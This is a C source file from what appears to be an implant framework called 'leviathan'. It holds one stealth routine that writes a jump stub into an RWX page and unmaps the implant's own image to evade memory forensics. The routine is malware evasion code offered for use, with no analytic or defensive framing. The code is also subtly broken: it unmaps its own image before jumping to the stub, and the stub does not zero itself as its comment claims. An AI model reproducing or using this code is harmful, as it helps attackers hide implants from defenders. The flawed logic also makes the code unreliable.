#include "../include/leviathan.h"
/*
 * self_unmap.c — unmap the implant's own image from memory AFTER
 * transferring control to a stub in private memory. The image on disk
 * and in VAD disappears; execution continues from anonymous RWX page.
 */
typedef NTSTATUS(NTAPI*pNtUnmapViewOfSection)(HANDLE,PVOID);
void lv_stealth5_self_unmap(void*new_home,void(*payload)(void*),void*ctx){
 /* relocate ourselves into private page first */
 u8*self=(u8*)GetModuleHandleA(0);
 /* stub that calls payload then zeroes itself */
 u8*stub=(u8*)VirtualAlloc(0,0x40,0x3000,0x40);
 if(!stub)return;
 /* mov rcx, ctx ; mov rax, payload ; jmp rax */
 stub[0]=0x48;stub[1]=0xB9;*(u64*)(stub+2)=(u64)ctx;
 stub[10]=0x48;stub[11]=0xB8;*(u64*)(stub+12)=(u64)payload;
 stub[20]=0xFF;stub[21]=0xE0;
 /* free ourselves once we've left our own pages */
 HMODULE ntdll=GetModuleHandleA("ntdll.dll");
 pNtUnmapViewOfSection unmap=(pNtUnmapViewOfSection)GetProcAddress(ntdll,"NtUnmapViewOfSection");
 if(unmap&&new_home)unmap((HANDLE)-1,self);
 /* jump to the stub in private memory */
 ((void(*)(void))stub)();
}
